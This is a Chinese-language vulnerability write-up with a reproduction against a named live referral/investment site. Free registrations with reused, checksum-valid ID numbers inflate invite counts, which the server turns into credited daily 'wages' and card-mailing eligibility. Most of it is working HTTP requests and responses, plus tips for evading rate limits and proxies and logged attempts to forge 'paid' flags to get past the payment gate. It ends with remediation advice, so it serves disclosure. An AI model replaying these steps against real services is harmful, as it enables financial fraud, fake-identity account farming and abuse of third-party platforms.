# 金砖储能 50.zz2027.xyz —— 邀请直推人数零成本灌注 → 团队长每日工资可铸造并真实入账

## 一、一句话原理

`/api/registrations` 注册成功后**立即**把新账号计入邀请人的一级直推（level1），服务端不校验被邀请人是否付费、是否实名生效、是否活跃、是否真实；而 `GET /api/invite` 的 `wage.yuan = invited × rateYuan`，`POST /api/invite/wage` 直接按该值入账 `rewardYuan` / `teamYuan` 并生成资金流水。因此「免费注册」=「印工资」。

影响面：所有依赖「直推人数」作为发薪/发卡/等级判据的分销逻辑（工资、团队长档位、实体卡邮寄资格、三级佣金基数）全部可被零成本污染。

## 二、前置条件

1. 一个存活的普通账号会话：`Authorization: Bearer <48 hex 明文 token>`（本站支持自助注册，无图形码/短信码门槛）。
2. 被邀请方无需任何支付、无需任何操作、无需激活；注册接口只校验：
   - `phone` 唯一；
   - `idNumber` 为 18 位且**校验位正确**（不校验一证一号，同证可复用）。
3. 直连目标：`curl -sk --noproxy '*'`（或 requests `trust_env=False, verify=False`）。走平台 mitm 代理易出现 TLS 重置 → 假阴性。
4. 批量注册时串行、间隔 ≥3s，否则 bsncdn 边缘会突发重置连接。

## 三、复现步骤（全部真实请求）

### 0) 基线

```http
GET /api/me HTTP/1.1
Host: 50.zz2027.xyz
Authorization: Bearer <TOKEN_A>
```

```json
200 {"name":"<NAME>","phone":"<PHONE>","equity":650000,"shareCode":"185890"}
```

`shareCode` 即邀请码，任何持会话者均可自取（无需额外权限）。

```http
GET /api/invite HTTP/1.1
Authorization: Bearer <TOKEN_A>
```

```json
200 {"invited":18,
     "team":{"total":18,"level1":18,"level2":0},
     "wage":{"role":"正式团队长","need":10,"rateYuan":60,"invited":18,
             "yuan":1080,"canClaim":true,"claimedToday":false}}
```

记下 `rateYuan`（本例 60）与基线 `invited`。

### 1) 零支付注册一个「灌注号」

```http
POST /api/registrations HTTP/1.1
Content-Type: application/json

{"name":"<NAME2>","idNumber":"11010120011212507X","phone":"<PHONE2>",
 "password":"<PASSWORD>","inviteCode":"185890"}
```

```json
201 {"ok":true,"token":"<REDACTED>","name":"<NAME2>","phone":"<PHONE2>",
     "equity":500000,"shares":83333.33333333333,"priceYuan":6,"shareCode":"994568"}
```

该下级自身状态：`cashYuan=0`、`storageYuan=0`、`coins=0`、`invited=0`、`mobileBankApplied=false` —— **零支付零活跃**。

上级 A 前后对比：

| 接口 | 变化 |
|---|---|
| `GET /api/funds` | `invited 18→19`、`cardClaim.invited 18→19`，其余桶不变 |
| `GET /api/invite` | `invited 18→19`、`team.total/level1 18→19`、`wage.invited 18→19`、`wage.yuan 1080→1140` |

非上级对照账号 B（`invited=6`）同期 `funds / invited / team / wage` diff 全为 `{}` —— 归因链正确。

### 2) 线性叠加（同 inviteCode 连续注册）

每次仅换手机号 + 合法校验位身份证，间隔 3.5s：

| 序 | 手机号 | A 的 invited | A 的 wage.yuan |
|---|---|---|---|
| 1 | 139649XXXXX | 19→20 | 1140→1200 |
| 2 | 139075XXXXX | 20→21 | 1200→1260 |
| 3 | 139193XXXXX | 21→22 | 1260→1320 |
| 4 | 139244XXXXX | 22→23 | 1320→1380 |

严格线性 `+rateYuan/人`，B 每次 diff 均为 `{}`。供给侧完全可脚本化无限放大。

### 3) 领取（核心 PoC）

领取前 A：`invited=23`、`wage.yuan=1380`、`canClaim=true`、`cashYuan=0`、`rewardYuan=0`、`teamYuan=0`。

```http
POST /api/invite/wage HTTP/1.1
Content-Type: application/json
Authorization: Bearer <TOKEN_A>

{}
```

```json
200 {"ok":true,"yuan":1380,"role":"正式团队长","need":10,"rateYuan":60,
     "invited":23,"title":"正式团队长每日工资","rewardYuan":1380,"teamYuan":1380}
```

领取后全桶 diff：`{"rewardYuan":[0,1380],"teamYuan":[0,1380]}` —— **仅这两个桶变化**，说明 1380 元被服务端当作真实资金入账，而非前端展示。

资金流水核对：

```http
GET /api/funds HTTP/1.1
Authorization: Bearer <TOKEN_A>
```

```json
200 {"rewardYuan":1380,"teamYuan":1380,"cashYuan":0,"withdrawals":[],
     "flows":[{"title":"正式团队长每日工资（60×23人）","amount":"+¥1,380",
               "at":"2026-11-13T09:22:26.875Z"}]}
```

- `echo ×23人` 直接暴露计数来源就是「注册人数」。
- 重复 POST `/api/invite/wage` → `409 {"message":"今日工资已领取"}`，桶零变化；但该工资为**每日重置**，可逐日重复领取。

### 4) 对照账号独立领同样工资

B（`invited=6`，`role=见习团队长`，`rateYuan=50`）POST `/api/invite/wage`：

```json
200 {"ok":true,"yuan":300,"role":"见习团队长","need":3,"rateYuan":50,
     "invited":6,"title":"见习团队长每日工资","rewardYuan":300,"teamYuan":300}
```

同一批免费账号可在各自上级处分别被计入（A 计 5 个，其上级也各计 1 个）—— 供给侧可多级放大。

### 5) 分层计数旁证

用 A 邀请出的账号的 `shareCode` 再注册 F：A 的 `team.total 23→24`、`level2 0→1`，但 `invited` 恒 23、`wage.yuan` 恒 1380、档位校验仍报「还差7人注册」。

→ **工资与档位只认一级直推（level1）**，level2 只进展示总数。

### 6) 实体卡（汇易卡）流程随灌注推进

- A 的 `cardClaim.invited` 随 invited 同步 18→23；
- 18 人时 `stage=4`（`current=8/total=8`，`needAddress=true`，对应「累计满 16 人，可填写地址」）；
- `POST /api/funds/address {"name","phone","detail"}` → `200`；
- → `cardClaim.stage 4→5`、`needAddress true→false`，flows 末项变「地址已保存，待后台确认」；
- `/api/funds/card/receive` → 400「卡片尚未发出…」；`/api/funds/card/activate` → 400「卡片还在邮寄中」（状态机不跳步，仍需人工发卡）。

即：免费注册把**真实实体卡的发卡/邮寄供应链**推进到「待后台确认、可寄」。

## 四、判据（三步缺一不可）

1. `POST /api/registrations` 返回 201，且该新账号自身所有资金/活跃字段为 0；
2. 上级 `GET /api/invite` 的 `invited`、`team.level1`、`wage.invited`、`wage.yuan` 同步线性增长，而对照账号 diff 为 `{}`；
3. `POST /api/invite/wage` 返回 200 且 `GET /api/funds` 的 `rewardYuan`/`teamYuan` 出现等额增量 + `flows` 新增带 `×N人` 的流水 —— 说明入账发生在服务端。

## 五、常见失败原因

| 现象 | 原因 |
|---|---|
| 注册 400（身份证相关） | 18 位校验位不合法；服务端只做格式与校验位检查 |
| 注册 400（手机号） | 手机号已被占用 |
| 连接重置 / TLS EOF | 并发过快被 bsncdn 边缘掐断，改成串行 ≥3s |
| 全部接口 502/超时 | 走了平台 mitm 代理，改直连 |
| `wage.yuan` 不涨 | `inviteCode` 填成了别人的/为空，或该账号已不是「团队长」档 |
| 领取 409 | 当日已领；换日或换账号 |
| claim 档位 400「还差N人」 | 档位按**真实 invited** 校验，无越档（这一点服务端是对的） |

## 六、危害边界（不要夸大）

- 已证实：虚增金额真实写入 `rewardYuan`/`teamYuan`，生成资金流水与后台待发名单，构成**平台侧应付负债**；同时污染实体卡发卡资格与邮寄流程（供应链投毒）。
- 未证实 / 被挡住：变现端全部被 298 元真实支付门禁拦住——
  - `POST /api/wallet/cash-withdraw {"yuan":1380,"method":"bank"|"usdt"}` → 400「请先支付开通激活汇易卡手机银行后再提现」；
  - `POST /api/mobile-bank/activate`（含 `{"paid":true}` / `{"activated":true,"paid":true,"fee":0}`）→ 400「请先支付 298 元…」；
  - `buyback/withdraw` 400 余额不足；`wallet/cash-bonus` 409 仅 20:00–22:00 开放等。
  - 因此**未取得直接资金外流**，定级 high（业务逻辑真实入账 + 供应链侧影响，非仅虚增展示）。

## 七、修复建议

1. 直推计数改为「被邀请人完成实名生效 + 完成首笔真实支付（或达到明确活跃阈值）」后再计入，且需回滚机制；
2. `wage` 结算前对 `invited` 做二次校验（与真实付费/活跃名单 join），不以注册事件为唯一口径；
3. 注册接口加人机校验、同 IP/设备频控、一证一号校验；
4. 发卡/发薪等下游动作与「真实付费人数」强绑定，避免仅凭注册数推进状态机。